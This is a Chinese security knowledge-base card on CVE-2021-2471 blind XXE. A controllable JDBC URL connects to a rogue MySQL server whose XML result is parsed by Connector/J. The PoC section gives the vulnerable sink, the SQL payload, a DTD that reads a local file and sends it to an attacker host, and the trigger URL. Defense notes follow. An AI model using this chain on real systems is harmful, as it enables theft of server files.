---
id: web-java-component-mysql-jdbc-url-sqlxml-getsource-blind-xxe
title: 可控 JDBC URL 连恶意 MySQL 服务端 + SQLXML.getSource(DOMSource)：驱动解析查询结果 XML 触发盲 XXE 外带
type: scenario
domain: web
path: web/java/component
technique: mysql-jdbc-url-sqlxml-getsource-blind-xxe
tags:
- java
- jdbc
- mysql
- connector-j
- xxe
- sqlxml
- blind-xxe
- oob
- rogue-server
- second-order
cve:
- CVE-2021-2471
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1116
  verified_at: '2026-12-13T04:19:39+08:00'
  notes: 已对照原文全文及6张图片核对；JDBC URL入口、MysqlSQLXML.getSource DOMSource未加固解析、rogue MySQL应答投递XML、CONCAT拼接与盲XXE外带均与原文一致；原文未标驱动版本故未设affected_versions，CVE-2021-2471归属与既有已验证卡一致；未执行PoC
url: /docs/web/java/component/web-java-component-mysql-jdbc-url-sqlxml-getsource-blind-xxe/
draft: false
kb_aliases:
- JDBC URL 可控 XXE
- 恶意 MySQL 服务端投递 XXE
- SQLXML 盲 XXE
- getSQLXML getSource 盲打
- JDBC 驱动二次 XXE 外带
- rogue MySQL XML 投递
---

## 一句话结论

当应用把用户可控的 JDBC URL 直接交给 `DriverManager.getConnection()`，并对随后固定查询的结果列调用 `SQLXML.getSource(DOMSource.class)` 时，攻击者可把连接指向自建 MySQL 服务端、在查询结果里返回带外部实体的 XML；Connector/J 内部用未加固的 `DocumentBuilderFactory` 解析这段 XML，即使解析出的 DOM 被应用丢弃不回显，也能通过外部 DTD 参数实体把服务器本地文件内容拼进 HTTP 请求外带（盲 XXE）。

## 原理

- **入口是 JDBC URL 注入**：控制器把请求参数 `jdbc_conn` 原样传入 `DriverManager.getConnection(jdbc_conn)`。JDBC URL 决定连接哪台服务器，因此攻击者可以让应用连到自己完全控制的 MySQL 服务端；此后应用执行的固定 SQL（如 `select * from exp`）由攻击者的服务端应答，结果集的每一行、每一列内容都是攻击者预置的。
- **Sink 在驱动内部**：`ResultSet.getSQLXML("content")` 把该列作为 SQLXML 对象取出，`getSource(DOMSource.class)` 在 `MysqlSQLXML` 里执行 `DocumentBuilderFactory.newInstance()` + `setNamespaceAware(true)` 后直接 `builder.parse(...)`，没有设置 `FEATURE_SECURE_PROCESSING`、`disallow-doctype-decl`、关闭外部实体等任何 JAXP 加固项。JAXP 默认允许 DOCTYPE 与外部实体，于是字段里的 `<!DOCTYPE ... <!ENTITY % remote SYSTEM "http://...">` 会被真实展开。这段解析发生在 JDBC 驱动内部，应用自身对 XML 解析器的加固配置覆盖不到。
- **为什么可盲打**：控制器拿到 `DOMSource` 后不输出、不保存，直接进入下一轮循环，解析结果对攻击者不可见；但实体展开发生在 `parse` 过程中，与外带动作同步完成，所以不需要回显——用外部 DTD 参数实体：`%file` 读取目标文件，`%int` 动态构造 `%send` 实体，`%send` 的 URL 里携带 `%file` 的内容，解析器解析时 JVM 主动向攻击者 HTTP 监听端口发起带文件内容的 GET 请求。
- **数据来源与 sink 的组合是问题核心**：单独"JDBC URL 可控"只是 SSRF/接管数据库应答；单独"SQLXML.getSource(DOMSource)"需要能把恶意 XML 写进数据库；两者同时存在时，攻击者无需任何写库能力，恶意 XML 直接由攻击者的服务端在应答里给出，链路成立。原文所展示的 `MysqlSQLXML.getSource` 实现与 CVE-2021-2471（Connector/J 8.0.27 之前 DOMSource 分支未加固）所修代码一致，原文未标注具体驱动版本。

## 触发条件

- 应用把用户可控的 JDBC URL（或 host/连接参数）直接传给 `DriverManager.getConnection()`，常见于数据源测试连接、报表/ETL 连接配置、多租户动态数据源等功能。
- 同一流程中对查询结果调用 `ResultSet.getSQLXML(...)` 并继续 `getSource(DOMSource.class)`（同版本 `SAXSource` 分支也未加固，效果等价）。
- 所用 MySQL Connector/J 为 `MysqlSQLXML` 未加固的版本（8.0.27 之前）。
- 目标可出网访问攻击者的 MySQL 服务端（原文要求公网 MySQL），并能向攻击者 HTTP/DNS 监听发起请求；不出网时只能退化为报错/侧信道判断。
- 应用执行的查询相对固定（原文为 `select * from exp`），攻击者按查询需要预置同名表和列即可。

## 利用步骤

1. 审计代码：定位 `DriverManager.getConnection(用户输入)`，确认同一流程存在 `getSQLXML(...).getSource(DOMSource.class)`；记下固定查询涉及的表名/列名（决定 rogue 服务端要返回什么）。
2. 搭建攻击者可控的 MySQL 服务端（公网可达），按查询建表并插入恶意 XML：表结构需匹配应用查询的列（原文 `exp(id, content XML)`，应用只取 `content` 列）。
3. 在攻击者 HTTP 服务上放置外部 DTD（`file.dtd`），并用 `nc` 等监听外带端口。
4. 请求漏洞接口，`jdbc_conn` 指向恶意服务端，如 `jdbc:mysql://user:pass@<ATTACKER>:3306/db?serverTimezone=UTC`。原文踩坑：`?user=root&password=...` 形式未被采纳（报 using password: NO），改用 `user:pass@host` 形式；服务端时区不被驱动识别时需加 `serverTimezone` 参数。
5. 应用建连后执行固定查询，结果列的 XML 被驱动解析：先拉取 `file.dtd`，随后 `%file` 读取本地文件、`%send` 触发带文件内容的 HTTP 请求。
6. 监听端收到形如 `GET /?p=<flag内容> HTTP/1.1` 的请求，完成外带。
7. 插库注意：构造恶意 XML 用 `CONCAT(...)` 拼接；MySQL 默认把 `||` 当逻辑或，原文用 `||` 导致列值被截断成 DOUBLE 警告、数据损坏。

## PoC

应用侧 sink（最小化）：

```java
Class.forName("com.mysql.cj.jdbc.Driver");
Connection connection = DriverManager.getConnection(jdbcConn); // 用户可控
Statement statement = connection.createStatement();
statement.execute("select * from exp");
ResultSet rs = statement.getResultSet();
while (rs.next()) {
    SQLXML sqlxml = rs.getSQLXML("content");
    sqlxml.getSource(DOMSource.class); // 驱动内解析，DOM 被丢弃，盲 XXE
}
```

恶意服务端上的预置数据：

```sql
CREATE TABLE exp (id INT AUTO_INCREMENT PRIMARY KEY, content XML);
INSERT INTO exp (content) VALUES (CONCAT(
  '<?xml version="1.0" encoding="UTF-8"?>',
  '<!DOCTYPE convert [',
  '<!ENTITY % remote SYSTEM "http://<ATTACKER>/file.dtd">',
  '%remote;%int;%send;',
  ']>'
));
-- 用 CONCAT 而非 ||（MySQL 默认 || 为逻辑或，会截断/警告）
```

外部 DTD（file.dtd）：

```xml
<!ENTITY % file SYSTEM "file:///flag">
<!ENTITY % int "<!ENTITY &#37; send SYSTEM 'http://<ATTACKER>:2333?p=%file;'>">
```

触发与外带：

```text
jdbc_conn=jdbc:mysql://user:pass@<ATTACKER>:3306/db?serverTimezone=UTC
nc -lvp 2333        # 收到 GET /?p=<目标文件内容> HTTP/1.1
```

## 变体与关联

- **变体（有回显）**：若应用回显/保存 DOM 或把解析错误带进响应，可直接用一般实体 `<!ENTITY xxe SYSTEM "file:///...">` + `&xxe;` 做有回显文件读取，无需外部 DTD。
- **变体（仅 DNS 出网）**：把 `%remote` 或 `%send` 指向 DNSLog 服务确认解析；文件内容外带受 URL 长度限制，含换行/特殊字符时可用 CDATA 拼接技巧。
- **变体（分支）**：同版本 `getSource(SAXSource.class)` 分支同样未加固，应用调用 SAXSource 时同样成立。
- **同一入口的其它 sink**：JDBC URL 可控还可以打开 `autoDeserialize=true` 走反序列化 RCE，或用 `allowLoadLocalInfile` 读文件——区别只在驱动侧 sink，入口条件相同。
- **关联**：[[web-java-component-mysql-connector-j-sqlxml-getsource-dom-xxe]]（同一驱动 sink，但数据来源是"写进正规数据库字段"）；[[web-generic-xxe-oob-exfil]]（盲 XXE 外带通用手法）；[[web-generic-sqli-db-endpoint-controllable-rogue-mysql-source-read-udf]]（数据库地址可控 + rogue MySQL 读源码）；[[web-java-deserialization-mysql-jdbc-url-autodeserialize-rce]]（同一可控 JDBC URL 入口，反序列化 sink）。

## 检测与防御

- **根治入口**：禁止把用户输入拼进 JDBC URL；数据源配置使用白名单（主机、库名、参数全部预置），连接测试只允许预置数据源。对用户可指定数据库地址的功能按 SSRF 对待，限制出站 3306。
- **升级驱动**：MySQL Connector/J 升级到 8.0.27 及以上（修复 `MysqlSQLXML` 的 DOMSource/SAXSource 分支），或启用 JAXP 全局加固（`javax.xml.accessExternalDTD=""`、`FEATURE_SECURE_PROCESSING`）。
- **检测**：应用进程出现到陌生公网 3306 的连接；JVM 发起携带长查询串/敏感内容的异常 HTTP/DNS 请求；数据库 XML 列值中出现 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM` 特征；`DocumentBuilder.parse` 相关 `SAXParseException`。
- **响应**：确认后立即下线该连接测试功能，排查被读取的文件（flag、配置文件、凭据），轮换密钥并升级驱动。
